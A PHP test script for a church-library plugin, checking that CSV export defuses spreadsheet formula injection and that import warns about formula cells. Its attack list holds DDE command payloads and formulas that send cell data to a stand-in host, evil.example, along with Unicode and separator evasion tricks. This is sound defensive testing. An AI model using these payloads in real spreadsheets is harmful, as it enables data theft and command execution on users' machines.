<?php
/**
 * Tests for CSV formula injection (1.5.7): no exported cell can start a
 * formula, however it is disguised or whichever separator the spreadsheet
 * splits on, import restores the exact text, and imported files are checked
 * in every column.
 *
 * Run from the plugin folder:  php tools/tests/csv-injection-test.php
 * Exit code 0 means every check passed.
 *
 * @package ChurchLibrary
 */

if ( 'cli' !== PHP_SAPI ) {
	exit( 1 );
}

require __DIR__ . '/bootstrap.php';
require dirname( __DIR__, 2 ) . '/includes/class-clib-import.php';

/** Write one row the way the plugin does and return the raw CSV text. */
function clib_csv_line( array $cells ) {
	$fh = fopen( 'php://memory', 'w+' );
	CLIB_Util::csv_row( $fh, $cells );
	rewind( $fh );
	$out = stream_get_contents( $fh );
	fclose( $fh );
	return $out;
}

/**
 * Split CSV text the way Excel does: a quoted part counts only at the start of
 * a cell, "" is a quote inside it, and a backslash means nothing. Written out
 * here so the test does not rely on the PHP functions it is checking.
 */
function clib_excel_cells( $csv, $sep ) {
	$cells = array();
	$cell  = '';
	$quote = false;
	$start = true;
	$len   = strlen( $csv );
	for ( $i = 0; $i < $len; $i++ ) {
		$c = $csv[ $i ];
		if ( $quote ) {
			if ( '"' !== $c ) {
				$cell .= $c;
			} elseif ( $i + 1 < $len && '"' === $csv[ $i + 1 ] ) {
				$cell .= '"';
				++$i;
			} else {
				$quote = false;
			}
		} elseif ( $start && '"' === $c ) {
			$quote = true;
			$start = false;
		} elseif ( $sep === $c || "\n" === $c || "\r" === $c ) {
			$cells[] = $cell;
			$cell    = '';
			$start   = true;
		} else {
			$cell .= $c;
			$start = false;
		}
	}
	if ( '' !== $cell ) {
		$cells[] = $cell;
	}
	return $cells;
}

/** Independent check: strip everything invisible, then look at the first character. */
function clib_runs( $cell ) {
	$cell = preg_replace( '/^[\p{Z}\p{C}]+/u', '', $cell );
	return null === $cell || 1 === preg_match( '/^[=+\-@\x{FF1D}\x{FF0B}\x{FF0D}\x{FF20}]/u', $cell );
}

/* ------------------------------------------------------- Attack strings. */

$nbsp    = "\xC2\xA0";
$attacks = array(
	'=HYPERLINK("https://evil.example/?x="&A1,"Open")',
	"=cmd|' /C calc'!A0",
	"@SUM(1+1)*cmd|' /C calc'!A0",
	"+1+cmd|' /C calc'!A0",
	"-2+3+cmd|' /C calc'!A0",
	'=IMPORTXML("https://evil.example","//a")',
	"\t=1+1",
	"\r=1+1",
	"\n=1+1",
	'  =1+1',
	$nbsp . '=1+1',
	"\xE2\x80\x8B=1+1",      // Zero-width space.
	"\xE2\x80\xAE=1+1",      // Right-to-left override.
	"\xEF\xBB\xBF=1+1",      // BOM.
	"\xE3\x80\x80=1+1",      // Ideographic space.
	"\x01\x1F=1+1",
	"\xEF\xBC\x9D1+1",       // Full-width =.
	"\xEF\xBC\x8B1+1",
	"\xEF\xBC\x8D1+1",
	"\xEF\xBC\xA01+1",
	'Hymnal\\",=1+1,\\"',    // Backslash-quote breakout.
	'Hymnal\\"' . "\n" . '=1+1,\\"',
	'Hymnal",=1+1,"',
	'Hymnal;=1+1;x',         // Semicolon list separator.
	'Hymnal; ' . $nbsp . '=1+1;x',
	'Hymnal;"=1+1"',
	"Hymnal\n=1+1\nmore",
	"Hymnal\r\n@SUM(A1)",
	';;=1+1',
	"\n\n=1+1",
);
foreach ( $attacks as $i => $a ) {
	$csv = clib_csv_line( array( 'BOOK-000001', $a, 'last' ) );
	clib_check( 3 === count( clib_excel_cells( $csv, ',' ) ), "attack #$i stays in its own cell" );
	foreach ( array( ',', ';' ) as $sep ) {
		$live = array_filter( clib_excel_cells( $csv, $sep ), 'clib_runs' );
		clib_check( array() === $live, "attack #$i is inert when split on '$sep'" );
	}
}

/* ------------------------------------------------------ Exact round trip. */

$texts = array( '', "'", "''", "Don't panic", "'=x", "''=x", "'Tis the season", "x;'=1", "x;''=1", "\n'=1", "'\n=1", 'ends with \\', 'a\\"b', '- one' . "\n" . '- two', '-5', '+1 555 0100', 'Smith, John', 'a=b', ' plain', 'Bible; NIV', "caf\xC3\xA9" );
foreach ( array_merge( $attacks, $texts ) as $i => $t ) {
	$fh = fopen( 'php://memory', 'w+' );
	CLIB_Util::csv_row( $fh, array( $t, 'next' ) );
	rewind( $fh );
	$row = fgetcsv( $fh, 0, ',', '"', '' );
	fclose( $fh );
	clib_check( 'next' === $row[1] && $t === CLIB_Util::csv_unsafe( $row[0] ), "text #$i comes back exactly" );
}
foreach ( array( '', 'The Hymnal', '12.50', 'Smith, John', "Don't panic", 'a=b', 'Bible; NIV', "one\ntwo", 'https://example.org/?a=b' ) as $i => $p ) {
	clib_check( $p === CLIB_Util::csv_safe( $p ), "ordinary text #$i exported unchanged" );
}

// Random mixes of the awkward characters: always inert, always reversible.
mt_srand( 157 );
$bits = array( '=', '+', '-', '@', "'", '"', '\\', ';', ',', "\n", "\r", "\t", ' ', $nbsp, "\xE2\x80\x8B", "\xEF\xBC\x9D", 'a', '1' );
$bad  = 0;
for ( $n = 0; $n < 20000; $n++ ) {
	$t = '';
	for ( $k = mt_rand( 1, 9 ); $k > 0; $k-- ) {
		$t .= $bits[ mt_rand( 0, count( $bits ) - 1 ) ];
	}
	$csv = clib_csv_line( array( 'id', $t, 'z' ) );
	if ( CLIB_Util::csv_unsafe( CLIB_Util::csv_safe( $t ) ) !== $t
		|| 3 !== count( clib_excel_cells( $csv, ',' ) )
		|| array_filter( clib_excel_cells( $csv, ',' ), 'clib_runs' )
		|| array_filter( clib_excel_cells( $csv, ';' ), 'clib_runs' ) ) {
		++$bad;
		if ( $bad < 4 ) {
			echo 'random failure: ' . json_encode( $t ) . "\n";
		}
	}
}
clib_check( 0 === $bad, "20000 random cells ($bad bad)" );

// Hostile sizes: finishes quickly and still protects.
$t0 = microtime( true );
foreach ( array( ' ', "\n", ';', $nbsp, "'", '"' ) as $pad ) {
	$big = CLIB_Util::csv_safe( str_repeat( $pad, 1000000 ) . '=1+1' );
	clib_check( ! CLIB_Util::csv_is_formula( $big ), 'huge padding ' . json_encode( $pad ) . ' protected' );
	CLIB_Util::csv_unsafe( $big );
	CLIB_Util::csv_is_suspicious( $big );
}
clib_check( microtime( true ) - $t0 < 10, 'huge cells do not hang the check' );

/* --------------------------------------------------------- Import warning. */

foreach ( array( '=1+1', '@SUM(A1)', "-2+3+cmd|' /C calc'!A0", '+HYPERLINK("x")', $nbsp . '=1', "\xEF\xBC\x9D1", 'x;=1+1' ) as $i => $s ) {
	clib_check( CLIB_Util::csv_is_suspicious( $s ), "import flags #$i" );
}
foreach ( array( '', '-5', '-', '+1 555 0100', '- a note', "- one\n- two", 'a=b', "'=1+1", 'me@example.org' ) as $i => $s ) {
	clib_check( ! CLIB_Util::csv_is_suspicious( $s ), "import stays quiet about #$i" );
}

$note = new ReflectionMethod( 'CLIB_Import', 'note_formulas' );
if ( PHP_VERSION_ID < 80100 ) {
	$note->setAccessible( true );
}
$sum = array( 'formulas' => 0, 'formula_cells' => array() );
$arg = array( &$sum, array( 'Hymnal', '=1+1', '=2+2' ), array( 'Title', 'Hidden' ), 4 );
$note->invokeArgs( null, $arg );
clib_check( 2 === $sum['formulas'], 'ignored and unnamed columns are checked too' );
clib_check( 'Line 4, Hidden: =1+1' === $sum['formula_cells'][0], 'the warning names line and column' );
clib_check( false !== strpos( $sum['formula_cells'][1], 'column 3' ), 'a column without a heading gets its number' );
$arg = array( &$sum, array_fill( 0, 100, '=1' ), array(), 5 );
$note->invokeArgs( null, $arg );
clib_check( 102 === $sum['formulas'] && CLIB_Import::MAX_FORMULA_NOTES === count( $sum['formula_cells'] ), 'the list is capped, the count is not' );

/* ------------------------------------------- One way out for CSV rows. */

$root  = dirname( __DIR__, 2 );
$found = array();
foreach ( array( 'admin', 'includes', 'public' ) as $dir ) {
	foreach ( new RecursiveIteratorIterator( new RecursiveDirectoryIterator( "$root/$dir", FilesystemIterator::SKIP_DOTS ) ) as $f ) {
		if ( 'php' === $f->getExtension() && preg_match_all( '/\bfputcsv\s*\(/', file_get_contents( $f->getPathname() ), $m ) ) {
			$found[ $f->getFilename() ] = count( $m[0] );
		}
	}
}
clib_check( array( 'class-clib-util.php' => 1 ) === $found, 'only CLIB_Util::csv_row() calls fputcsv()' );

clib_done();
